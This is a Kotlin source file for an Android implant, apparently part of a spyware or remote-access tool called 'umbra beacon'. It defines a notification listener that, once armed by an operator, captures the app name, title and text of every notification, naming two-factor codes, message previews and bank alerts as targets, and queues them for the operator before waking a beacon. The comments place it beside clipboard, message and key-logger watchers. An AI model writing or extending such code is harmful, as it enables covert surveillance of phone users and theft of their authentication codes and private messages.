package io.umbra.beacon

import android.app.Notification
import android.content.Context
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.provider.Settings

/**
 * The listener of the notifications.
 *
 * The third watcher of the phone, beside the messages and the clipboard:
 * what arrives in the shade of the phone -- the code of the second
 * factor, the preview of a message, the warning of a bank -- is queued
 * for the operator the way the other watchers queue theirs.
 *
 * The listener is a service of the platform, and the platform owns its
 * life: the user enables it in the settings, Android keeps it bound, and
 * until both happen nothing is captured.  The status says so, the way
 * the key logger says when its service is not enabled.
 *
 * Arming the watcher is what the `start` action means here: there is no
 * listener to register in code, only a flag of the implant that decides
 * whether a posted notification is queued or let go.
 */
class UmbraNotificationListener : NotificationListenerService() {
    override fun onNotificationPosted(posted: StatusBarNotification?) {
        if (posted == null) return
        NotificationsWatch.capture(this, posted)
    }
}

/** The watcher of the notifications, in the shape of the other watchers. */
object NotificationsWatch {
    /** Whether the watcher is armed. */
    @Volatile private var armed = false

    /**
     * Whether the user enabled this application as a notification listener.
     *
     * The platform keeps the enabled listeners in a setting of the
     * system: a colon-separated list of the components that are on.
     */
    fun listenerEnabled(context: Context): Boolean {
        val enabled = Settings.Secure.getString(
            context.contentResolver,
            Settings.Secure.ENABLED_NOTIFICATION_LISTENERS,
        ) ?: return false
        return enabled.split(':').any { it.startsWith(context.packageName) }
    }

    /** Arm the watcher.  Arming is not listening: that needs the settings. */
    fun start(context: Context): String {
        if (armed) return "the watcher of the notifications is already running"
        armed = true
        return if (listenerEnabled(context)) {
            "the watcher of the notifications is running: every notification is queued"
        } else {
            "the watcher of the notifications is armed, but the notification listener is " +
                "not enabled: turn this application on in the settings, or nothing will be captured"
        }
    }

    /** Disarm the watcher. */
    fun stop(): String {
        val was = armed
        armed = false
        return if (was) {
            "the watcher of the notifications was stopped"
        } else {
            "the watcher of the notifications was not running"
        }
    }

    /** Whether the watcher is armed. */
    fun running(): Boolean = armed

    /** What the phone says about the watcher. */
    fun status(context: Context, label: String = "notifications.watch"): String {
        val listener = if (listenerEnabled(context)) {
            "the notification listener is enabled"
        } else {
            "the notification listener is NOT enabled: nothing can be captured until the user turns it on"
        }
        return "$label: the watcher is " + (if (armed) "running" else "stopped") +
            "\n$label: $listener" +
            "\n$label: the queue holds " +
            Watch.count(context.filesDir.absolutePath) + " items\n"
    }

    /**
     * Take one notification, if the watcher is armed.
     *
     * The package, the title and the text are what the shade shows; the
     * time is when the phone posted it.  Group summaries carry no text of
     * their own and are let go.
     */
    fun capture(context: Context, posted: StatusBarNotification) {
        if (!armed) return
        try {
            val extras = posted.notification.extras
            val title = extras.getCharSequence(Notification.EXTRA_TITLE)?.toString()?.trim() ?: ""
            val text = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString()?.trim() ?: ""
            if (title.isEmpty() && text.isEmpty()) return
            val fields = LinkedHashMap<String, String>()
            fields["package"] = posted.packageName ?: ""
            if (title.isNotEmpty()) {
                fields["title"] = if (title.length > 256) title.take(256) else title
            }
            fields["text"] = if (text.length > 512) text.take(512) else text
            fields["when"] = posted.postTime.toString()
            Watch.append(context.filesDir.absolutePath, "notifications", fields)
            Watch.wakeBeacon()
        } catch (_: Throwable) {
            // One notification lost; the watcher stays alive.
        }
    }
}
